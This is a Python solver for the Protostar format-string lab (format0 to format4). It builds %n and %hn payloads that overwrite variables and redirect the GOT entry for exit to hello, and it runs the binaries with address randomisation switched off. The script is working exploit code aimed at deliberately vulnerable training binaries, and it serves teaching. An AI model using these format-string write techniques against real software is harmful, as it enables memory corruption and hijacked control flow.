# Protostar, Format Zero to Format Four. Run build.sh first, then: python3 format.py /tmp/lab
import os
import re
import subprocess
import sys
from struct import pack

lab = os.path.abspath(sys.argv[1])


def look(command, pattern):                        # reads one address out of nm or objdump
    text = subprocess.run(command.split(), cwd=lab, capture_output=True, text=True, check=True).stdout
    return int(re.search(pattern, text, re.M).group(1), 16)


def run(program, typed=b"", *args):
    screen, end = os.openpty()                     # a terminal, so nothing is lost when a program crashes
    # setarch -R switches address randomisation off, as on the old virtual machine. Only Format One needs it.
    process = subprocess.Popen(["setarch", "-R", os.path.join(lab, program), *args], stdin=subprocess.PIPE, stdout=end, env={})
    os.close(end)
    process.stdin.write(typed)
    process.stdin.close()
    text = b""
    try:
        while piece := os.read(screen, 65536):
            text += piece
    except OSError:                                # the program has ended
        process.wait()
    return text


def show(program, text):
    print(program + ":", text.replace(b"\r\n", b"\n").strip().splitlines()[-1].decode("latin1"))


# Zero: %64d becomes 64 characters, and the next four bytes land in the variable behind the buffer.
show("format0", run("format0", b"", b"%64d" + pack("<I", 0xDEADBEEF)))

# One: my text is far up the stack. Print 250 words from there and count which one is my own AAAA.
target = look("nm format1", r"^(\w+) B target")
for shift in range(4):                             # AAAA has to start on a multiple of four
    dots = b"." * shift
    stack = run("format1", b"", (dots + b"AAAA" + b"%08x" * 250).ljust(1010, b"."))[shift + 4:]
    words = [stack[i:i + 8] for i in range(0, 2000, 8)]
    if b"41414141" in words:                       # same length again, otherwise the stack moves
        place = words.index(b"41414141") + 1
        show("format1", run("format1", b"", (dots + pack("<I", target) + b"%%%d$n" % place).ljust(1010, b".")))
        break

# Two: 4 bytes of address and 60 of padding are 64 characters. %1$n writes that number to the address in front.
target = look("nm format2", r"^(\w+) B target")
show("format2", run("format2", pack("<I", target) + b"%60d%1$n\n"))

# Three: 0x01025544 in two halves, the smaller one first, because the count can only grow.
target = look("nm format3", r"^(\w+) B target")
show("format3", run("format3", pack("<II", target + 2, target) + b"%%%dd%%4$hn%%%dd%%5$hn\n" % (0x0102 - 8, 0x5544 - 0x0102)))

# Four: the table entry for exit gets the address of hello. The upper halves are the same, so two bytes are enough.
table, hello = look("objdump -R format4", r"^(\w+) \S+ +exit\b"), look("nm format4", r"^(\w+) T hello")
show("format4", run("format4", pack("<I", table) + b"%%%dd%%1$hn\n" % ((hello & 0xFFFF) - 4)))
